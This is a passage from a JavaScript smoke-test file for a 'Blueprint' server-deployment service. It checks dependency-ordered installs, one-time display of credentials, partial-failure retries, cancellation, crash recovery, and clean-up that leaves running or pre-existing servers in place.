    await assert.rejects(service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true } }), (error) => error.code === "DEPLOYMENT_BLOCKED");
    assert.strictEqual(state.installs.length, 0);
    const mc = await service.saveBlueprint({ ...base(), name: "MC", services: [{ key: "mc", name: "MC", templateId: "minecraft-paper" }] });
    await assert.rejects(service.deployBlueprint({ blueprintId: mc.id, nodeId: "node-1", approvals: { acknowledged: true } }), (error) => error.code === "EULA_REQUIRED");
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("D15", "a Blueprint is never deployed to the app's own entry, and nothing is read or installed for it", async () => {
    const { dir, state, overrides } = freshService();
    const calls = [];
    const record = (name) => async () => { calls.push(name); return {}; };
    service.configureBlueprintService({ configDir: dir, overrides: {
      ...overrides,
      getExecutionTarget: () => ({ type: "application-host", nodeId: "application-host" }),
      getNodeName: () => "Windows Desktop",
      listInstances: record("listInstances"),
      getDockerSnapshot: record("getDockerSnapshot"),
      getInstallPlanPreview: record("getInstallPlanPreview"),
      getAgentHealth: record("getAgentHealth"),
      getAgentSystem: record("getAgentSystem"),
    } });
    const saved = await service.saveBlueprint(base());
    const plan = await service.planDeployment({ blueprintId: saved.id, nodeId: "application-host" });
    assert.deepStrictEqual(plan.findings.filter((entry) => entry.severity === "block").map((entry) => entry.code), ["AGENT_REQUIRED"]);
    await assert.rejects(service.deployBlueprint({ blueprintId: saved.id, nodeId: "application-host", approvals: { acknowledged: true }, secrets: {} }), (error) => error.code === "DEPLOYMENT_BLOCKED");
    assert.deepStrictEqual(calls, []);
    assert.strictEqual(state.installs.length, 0);
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("D2", "services install in dependency order with backups; credentials are shown once and never written", async () => {
    const { dir, state } = freshService();
    const saved = await service.saveBlueprint({
      ...base(),
      services: [
        { key: "web", name: "Website", templateId: "docker-nginx", dependsOn: ["db"], ports: [8080] },
        { key: "db", name: "Database", templateId: "postgresql", ports: [5432] },
        { key: "mc", name: "Friends MC", templateId: "minecraft-paper", ports: [25565], backup: { intervalHours: 6, type: "world", keepLast: 12 } },
      ],
    });
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(deployment.id);
    const final = service.getDeployment(deployment.id);
    assert.strictEqual(final.state, "succeeded", JSON.stringify(final.services));
    assert.deepStrictEqual(state.installs.map((entry) => entry.templateId), ["postgresql", "docker-nginx", "minecraft-paper"]);
    assert.strictEqual(state.installs[2].options.acceptEula, true);
    assert.strictEqual(state.installs[2].options.start, false);
    assert.strictEqual(state.installs[0].options.id, "database");
    assert.ok(state.installs.every((entry) => /^blueprint:dep-[0-9a-f]+:/.test(entry.idempotencyKey)));
    assert.deepStrictEqual(state.schedules.map((entry) => [entry.instanceId, entry.intervalHours, entry.type, entry.keepLast]), [["friends-mc", 6, "world", 12]]);
    assert.ok(!readAllFiles(dir).includes("generated-pw-123"), "credentials never reach a file");
    assert.strictEqual(final.hasCredentials, true);
    const taken = service.takeDeploymentCredentials(deployment.id);
    assert.strictEqual(taken.credentials[0].credentials[0].secret, "generated-pw-123");
    assert.strictEqual(service.takeDeploymentCredentials(deployment.id).credentials.length, 0, "only once");
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("D3", "partial success: a failure skips dependents, keeps the rest, redacts the error; retry repairs", async () => {
    const { dir, state } = freshService();
    const saved = await service.saveBlueprint({
      ...base(),
      services: [
        { key: "mc", name: "MC", templateId: "minecraft-paper", ports: [25565] },
        { key: "prom", name: "Prometheus", templateId: "prometheus", ports: [9090] },
        { key: "graf", name: "Grafana", templateId: "grafana", dependsOn: ["prom"], ports: [3000] },
      ],
    });
    state.failTemplates.add("prometheus");
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(deployment.id);
    let record = service.getDeployment(deployment.id);
    assert.strictEqual(record.state, "partial");
    const byKey = Object.fromEntries(record.services.map((entry) => [entry.key, entry]));
    assert.strictEqual(byKey.mc.state, "done");
    assert.strictEqual(byKey.prom.state, "failed");
    assert.match(byKey.prom.error.message, /token=\[redacted\]/);
    assert.strictEqual(byKey.graf.state, "skipped");
    assert.strictEqual(byKey.graf.error.message, "Skipped because Prometheus didn't install.");
    assert.ok(record.log.every((line) => !/\bprom\b/.test(line.message)), "the log names servers, not keys");
    state.failTemplates.clear();
    const retried = await service.retryDeployment({ deploymentId: deployment.id, approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(retried.id);
    record = service.getDeployment(deployment.id);
    assert.strictEqual(record.state, "succeeded", JSON.stringify(record.services));
    assert.strictEqual(state.installs.filter((entry) => entry.templateId === "minecraft-paper").length, 1, "done services aren't reinstalled");
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("D4", "cancel stops at the next safe boundary; duplicates are refused while running", async () => {
    const { dir, state } = freshService();
    const saved = await service.saveBlueprint({ ...base(), services: [{ key: "a", name: "Prom", templateId: "prometheus" }, { key: "b", name: "Graf", templateId: "grafana", dependsOn: ["a"] }] });
    let release;
    state.hold = new Promise((resolve) => { release = resolve; });
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true } });
    await new Promise((resolve) => setTimeout(resolve, 30));
    await assert.rejects(service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true } }), (error) => ["DEPLOYMENT_IN_PROGRESS", "DEPLOYMENT_BLOCKED"].includes(error.code));
    const cancelling = await service.cancelDeployment(deployment.id);
    assert.strictEqual(cancelling.state, "cancelling");
    release();
    state.hold = null;
    await service._test.waitForRun(deployment.id);
    const record = service.getDeployment(deployment.id);
    assert.strictEqual(record.state, "cancelled");
    assert.strictEqual(record.services[0].state, "done", "the service in progress finishes");
    assert.strictEqual(record.services[1].state, "cancelled", "nothing after it starts");
    assert.strictEqual(state.installs.length, 1);
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("D5", "an interrupted deployment is recovered honestly and a retry reuses its own server", async () => {
    const { dir, state } = freshService();
    const saved = await service.saveBlueprint({ ...base(), services: [{ key: "mc", name: "MC", templateId: "minecraft-paper" }] });
    // Simulate the app stopping mid-install: a record left "running" with
    // the service marked as attempted, and the half-made server on disk.
    const file = service._test.paths().deployments;
    fs.writeFileSync(file, JSON.stringify({ schemaVersion: 1, deployments: [{
      id: "dep-crashed", blueprintId: saved.id, blueprintName: "MC", blueprint: model.normalizeBlueprint(saved), nodeId: "node-1", state: "running", createdAt: "2026-12-01T11:00:00.000Z",
      services: [{ key: "mc", name: "MC", templateId: "minecraft-paper", runtime: "java", instanceId: "mc", state: "installing", installAttempted: true, existedBefore: false, createdByDeployment: false }],
      log: [],
    }] }));
    state.instances.push({ id: "mc", templateId: "minecraft-paper" });
    const recovered = await service.recoverDeployments();
    assert.strictEqual(recovered.recovered, 1);
    let record = service.getDeployment("dep-crashed");
    assert.strictEqual(record.state, "interrupted");
    assert.strictEqual(record.services[0].state, "interrupted");
    await service.retryDeployment({ deploymentId: "dep-crashed", approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun("dep-crashed");
    record = service.getDeployment("dep-crashed");
    assert.strictEqual(record.state, "succeeded", JSON.stringify(record.services));
    assert.strictEqual(record.services[0].createdByDeployment, true);
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("D6", "a server that appears under the same name is never replaced", async () => {
    const { dir, state } = freshService();
    const saved = await service.saveBlueprint({ ...base(), services: [{ key: "a", name: "Prom", templateId: "prometheus" }, { key: "b", name: "Graf", templateId: "grafana" }] });
    const originalInstall = fakeEnvironment().overrides.installTemplate;
    // Someone creates "graf" by hand while Prometheus installs.
    const env = state;
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true } });
    env.containers.push({ name: "graf", ports: [] });
    await service._test.waitForRun(deployment.id);
    const record = service.getDeployment(deployment.id);
    const graf = record.services.find((entry) => entry.key === "b");
    assert.ok(graf.state === "failed" && graf.error.code === "NAME_TAKEN", JSON.stringify(graf));
    assert.strictEqual(record.state, "partial");
    assert.ok(typeof originalInstall === "function");
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("D7", "clean-up removes only what the deployment created; the record goes; pre-existing servers stay", async () => {
    const { dir, state } = freshService();
    state.instances.push({ id: "keep-me", templateId: "minecraft-paper", ports: [25599] });
    const saved = await service.saveBlueprint({ ...base(), services: [{ key: "mc", name: "MC", templateId: "minecraft-paper" }, { key: "p", name: "Prom", templateId: "prometheus" }] });
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(deployment.id);
    const keepRecord = await service.removeDeployment({ deploymentId: deployment.id, removeCreated: false });
    assert.strictEqual(keepRecord.removedRecord, true);
    assert.strictEqual(state.deleted.length, 0, "removing the record alone touches nothing");
    const second = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true, eula: true } }).catch((error) => error);
    assert.strictEqual(second.code, "DEPLOYMENT_BLOCKED", "the servers it made still exist, so names are taken");
    // A fresh deployment on a clean name set, then clean-up.
    state.instances = state.instances.filter((entry) => entry.id === "keep-me");
    state.containers = [];
    const third = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(third.id);
    const cleaned = await service.removeDeployment({ deploymentId: third.id, removeCreated: true });
    assert.deepStrictEqual(cleaned.removed.sort(), ["mc", "prom"]);
    assert.ok(state.instances.some((entry) => entry.id === "keep-me"));
    assert.ok(!state.deleted.includes("keep-me"));
    fs.rmSync(dir, { recursive: true, force: true });
  });
  const minecraftWithBackups = () => ({ ...base(), services: [{ key: "mc", name: "MC", templateId: "minecraft-paper", ports: [25565], backup: { intervalHours: 6, keepLast: 5 } }] });
  await check("D8", "a retry saves the backup schedule that failed, and only then is the deployment done", async () => {
    const { dir, state, overrides } = freshService();
    const saveSchedule = overrides.saveBackupSchedule;
    overrides.saveBackupSchedule = async () => { throw Object.assign(new Error("Agent busy"), { code: "AGENT_UNAVAILABLE" }); };
    const saved = await service.saveBlueprint(minecraftWithBackups());
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(deployment.id);
    assert.strictEqual(service.getDeployment(deployment.id).state, "partial");
    // Still failing: the retry must not call it done.
    await service.retryDeployment({ deploymentId: deployment.id, approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(deployment.id);
    assert.strictEqual(service.getDeployment(deployment.id).state, "partial", "a schedule that still isn't saved isn't success");
    overrides.saveBackupSchedule = saveSchedule;
    await service.retryDeployment({ deploymentId: deployment.id, approvals: { acknowledged: true } });
    await service._test.waitForRun(deployment.id);
    const record = service.getDeployment(deployment.id);
    assert.deepStrictEqual(state.schedules.map((entry) => [entry.instanceId, entry.intervalHours, entry.keepLast]), [["mc", 6, 5]]);
    assert.deepStrictEqual([record.state, record.services[0].backup.state, record.services[0].backup.error], ["succeeded", "done", undefined]);
    assert.strictEqual(state.installs.length, 1, "the server isn't installed again");
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("D9", "when the servers can't be read, nothing is installed over a server that may exist", async () => {
    const { dir, state, overrides } = freshService();
    const saved = await service.saveBlueprint(minecraftWithBackups());
    const list = overrides.listInstances;
    // A real server of the same template under this name: the installer would
    // reuse it.
    state.instances.push({ id: "mc", templateId: "minecraft-paper", ports: [25565] });
    overrides.listInstances = async () => { throw Object.assign(new Error("down"), { code: "AGENT_UNAVAILABLE" }); };
    await assert.rejects(service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true, eula: true } }), (error) => error.code === "DEPLOYMENT_BLOCKED");
    // The plan could read them, and the check right before the install can't.
    let reads = 0;
    overrides.listInstances = async () => { reads += 1; if (reads === 1) return { instances: [] }; throw new Error("down"); };
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(deployment.id);
    const record = service.getDeployment(deployment.id);
    assert.strictEqual(state.installs.length, 0, "nothing was installed");
    assert.deepStrictEqual([record.state, record.services[0].state, record.services[0].error?.code], ["failed", "failed", "WORKLOADS_UNREADABLE"]);
    assert.ok(!record.services[0].installAttempted, "the deployment doesn't claim the server");
    overrides.listInstances = list;
    const cleaned = await service.removeDeployment({ deploymentId: deployment.id, removeCreated: true });
    assert.deepStrictEqual([cleaned.removed, state.deleted], [[], []]);
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("D10", "clean-up keeps the record of servers it can't check", async () => {
    const { dir, state, overrides } = freshService();
    const saved = await service.saveBlueprint({ ...base(), services: [...minecraftWithBackups().services, { key: "p", name: "Prom", templateId: "prometheus" }] });
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(deployment.id);
    const list = overrides.listInstances;
    const snapshot = overrides.getDockerSnapshot;
    overrides.listInstances = async () => { throw new Error("down"); };
    // Docker stopped: its list is empty, which doesn't mean the container is gone.
    overrides.getDockerSnapshot = async () => ({ capabilities: { running: false }, containers: [] });
    const blind = await service.removeDeployment({ deploymentId: deployment.id, removeCreated: true });
    assert.strictEqual(blind.removedRecord, false);
    assert.deepStrictEqual(blind.kept.map((entry) => entry.instanceId).sort(), ["mc", "prom"]);
    assert.deepStrictEqual(state.deleted, []);
    overrides.listInstances = list;
    overrides.getDockerSnapshot = snapshot;
    const cleaned = await service.removeDeployment({ deploymentId: deployment.id, removeCreated: true });
    assert.deepStrictEqual([cleaned.removedRecord, cleaned.removed.sort()], [true, ["mc", "prom"]]);
    fs.rmSync(dir, { recursive: true, force: true });
  });
  // The container delete is "docker rm -f", so the promise "Running servers
  // are not removed" has to be kept here.
  await check("D11", "clean-up never removes a running server or container", async () => {
    const { dir, state } = freshService();
    const saved = await service.saveBlueprint({ ...base(), services: [...minecraftWithBackups().services, { key: "p", name: "Prom", templateId: "prometheus" }] });
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(deployment.id);
    state.instances[0].state = "Running";
    Object.assign(state.containers[0], { state: "running", status: "Up 2 minutes" });
    const result = await service.removeDeployment({ deploymentId: deployment.id, removeCreated: true });
    assert.deepStrictEqual([state.deleted, result.removedRecord], [[], false]);
    assert.ok(result.kept.length === 2 && result.kept.every((entry) => /running/i.test(entry.reason) && /stop it first/i.test(entry.reason)), JSON.stringify(result.kept));
    fs.rmSync(dir, { recursive: true, force: true });
  });
  // The job store replays a finished install for the same key. That is right
  // after a crash and wrong once the server is gone.
  await check("D12", "a removed server is really installed again by a retry", async () => {
    const { dir, state, overrides } = freshService();
    const install = overrides.installTemplate;
    const finished = new Map();
    overrides.installTemplate = async (payload) => {
      if (finished.has(payload.idempotencyKey)) return finished.get(payload.idempotencyKey);
      const result = await install(payload);
      finished.set(payload.idempotencyKey, result);
      return result;
    };
    const saved = await service.saveBlueprint({ ...base(), services: [{ key: "mc", name: "MC", templateId: "minecraft-paper" }, { key: "p", name: "Prom", templateId: "prometheus" }, { key: "g", name: "Graf", templateId: "grafana" }] });
    state.failTemplates.add("grafana");
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(deployment.id);
    // Clean-up removes MC and keeps the running container, so the record stays.
    Object.assign(state.containers.find((entry) => entry.name === "prom"), { state: "running" });
    const cleaned = await service.removeDeployment({ deploymentId: deployment.id, removeCreated: true });
    assert.deepStrictEqual(cleaned.removed, ["mc"]);
    state.failTemplates.clear();
    await service.retryDeployment({ deploymentId: deployment.id, approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(deployment.id);
    assert.ok(state.instances.some((entry) => entry.id === "mc"), "the server exists again");
    assert.strictEqual(service.getDeployment(deployment.id).state, "succeeded");
    // An install that finished just before a crash is still replayed, not repeated.
    const file = service._test.paths().deployments;
    const store = JSON.parse(fs.readFileSync(file, "utf8"));
    Object.assign(store.deployments[0], { state: "running" });
    store.deployments[0].services.find((entry) => entry.key === "mc").state = "installing";
    fs.writeFileSync(file, JSON.stringify(store));
    await service.recoverDeployments();
    const before = state.installs.length;
    await service.retryDeployment({ deploymentId: deployment.id, approvals: { acknowledged: true, eula: true } });
    await service._test.waitForRun(deployment.id);
    assert.deepStrictEqual([state.installs.length, service.getDeployment(deployment.id).state], [before, "succeeded"]);
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("D14", "a failed install that left nothing gives up the name: a server made by hand since is safe", async () => {
    const { dir, state } = freshService();
    const saved = await service.saveBlueprint({ ...base(), services: [{ key: "p", name: "Prom", templateId: "prometheus" }] });
    state.failTemplates.add("prometheus");
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true } });
    await service._test.waitForRun(deployment.id);
    state.failTemplates.clear();
    state.containers.push({ name: "prom", state: "exited", ports: [] });
    await assert.rejects(service.retryDeployment({ deploymentId: deployment.id, approvals: { acknowledged: true } }), (error) => error.code === "DEPLOYMENT_BLOCKED");
    const cleaned = await service.removeDeployment({ deploymentId: deployment.id, removeCreated: true });
    assert.deepStrictEqual([cleaned.removed, state.deleted, state.installs.length], [[], [], 1]);
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await check("D13", "two retries at once start one run", async () => {
    const { dir, state } = freshService();
    const saved = await service.saveBlueprint({ ...base(), services: [{ key: "p", name: "Prom", templateId: "prometheus" }] });
    state.failTemplates.add("prometheus");
    const deployment = await service.deployBlueprint({ blueprintId: saved.id, nodeId: "node-1", approvals: { acknowledged: true } });
    await service._test.waitForRun(deployment.id);
    state.failTemplates.clear();
    const retry = () => service.retryDeployment({ deploymentId: deployment.id, approvals: { acknowledged: true } });
    const outcomes = await Promise.allSettled([retry(), retry()]);
    await service._test.waitForRun(deployment.id);
    assert.deepStrictEqual(outcomes.map((entry) => entry.status).sort(), ["fulfilled", "rejected"]);
    assert.strictEqual(outcomes.find((entry) => entry.status === "rejected").reason.code, "DEPLOYMENT_IN_PROGRESS");
    assert.strictEqual(state.installs.length, 2, "one first attempt and one retry");
    fs.rmSync(dir, { recursive: true, force: true });
  });
}

async function main() {
  await modelChecks();
  await planChecks();
  await libraryChecks();
  await deploymentChecks();
  const failed = results.filter((entry) => !entry.ok);
  console.log(`\nBlueprint smoke: ${results.length - failed.length}/${results.length} passed.`);
  process.exit(failed.length ? 1 : 0);
}

main().catch((error) => {
  console.error(error);
  process.exit(1);
});
